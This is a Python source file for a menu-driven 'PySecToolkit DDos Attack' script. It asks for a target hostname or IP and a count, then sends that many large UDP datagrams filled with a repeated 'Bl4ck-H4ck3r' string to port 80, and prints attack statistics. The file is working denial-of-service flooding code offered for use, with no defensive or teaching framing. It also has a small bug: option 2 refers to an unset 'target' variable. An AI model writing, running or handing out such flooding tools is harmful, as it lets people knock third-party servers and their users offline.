import sys , os
import time
from datetime import datetime
from socket import *
from colorama import init


BLUE = '\033[34m'
GREEN = '\033[92m'
RED = '\033[31m'
YELLOW = "\033[33m"
LINK = "\033[94m"
MAGNETA = '\033[35m'
CYAN = '\033[36m'
WHITE = '\033[39m'
LRED = '\033[91m'
RESET = "\033[0;0m"

init()

def banner():
    print(BLUE +"""
 ===================================================== 
||             PySecToolkit DDos Attack             ||
 =====================================================  """ + CYAN + """ 
 =====================================================
||                                                   ||
||                   [1] Hostname                    ||
||                                                   ||
||                      [2] IP                       ||
||                                                   ||
||                     [3] Back                      ||
||                                                   ||
||                     [0] Exit                      ||
||                                                   ||
 ===================================================== """)

def get_target(target):
    try:
        ip = gethostbyname(target)
        return ip
    except gaierror:
        print(RED+"\n[-] Invalid hostname or IP."+RESET)
        return None

def ddos(ip,port,q):
    p = 0
    Message = 'Bl4ck-H4ck3r' * 2000
    time.sleep(2)
    start_time = time.time()
    while p<q:
        try:
            sock = socket(AF_INET,SOCK_DGRAM)
            sock.sendto(Message.encode(), (ip, port))
            p += 1
            print(f"\r{p}", end="", flush=True)
        except:
            print(RED+"\n[-] Invalid hostname or IP."+RESET)
            break
    elapsed = time.time() - start_time
    print(LINK)
    print("-" * 55)
    print(f"[+] Attack completed in {elapsed:.2f} seconds")
    print(f"Number of attack: {q}")
    print(RESET)

def main():
    banner()
    port = 80
    while 1:
        choice = input(YELLOW+"\n[$] Select option >>> "+RESET).strip()
        print()
        if not choice:
            print(RED+"[-] Invalid selection.")
            continue
        elif choice == '0':
            print(LRED+"\n[x] Exiting PySecToolkit..."+RESET)
            sys.exit()
        elif choice == '1':
            target = input(YELLOW+"[?] Enter target IP or hostname: "+RESET).strip()
            if not target:
                continue
            ip = get_target(target)
        elif choice == '2':
            ip = input(YELLOW+"[?] Enter target IP or hostname: "+RESET).strip()
            if not target:
                continue
        elif choice == "3":
            print(LRED+"\n[<-] Back to main menu"+RESET)
            break
        else:
            print(RED+"[-] Invalid option."+RESET)
            continue
        try:
            q = int(input(YELLOW+"\n[?] Enter numbers: "+RESET).strip())
            if not q:
                continue
        except:
            print(RED+"\n[-] Invalid int number"+RESET)
            continue
        print(MAGNETA)
        print(f"[*] Target: {target} ({ip})")
        print(f"[*] number of requests: {q}")
        print(f"[*] Started at: {datetime.now()}")
        print(RESET)
        ddos(ip,port,q)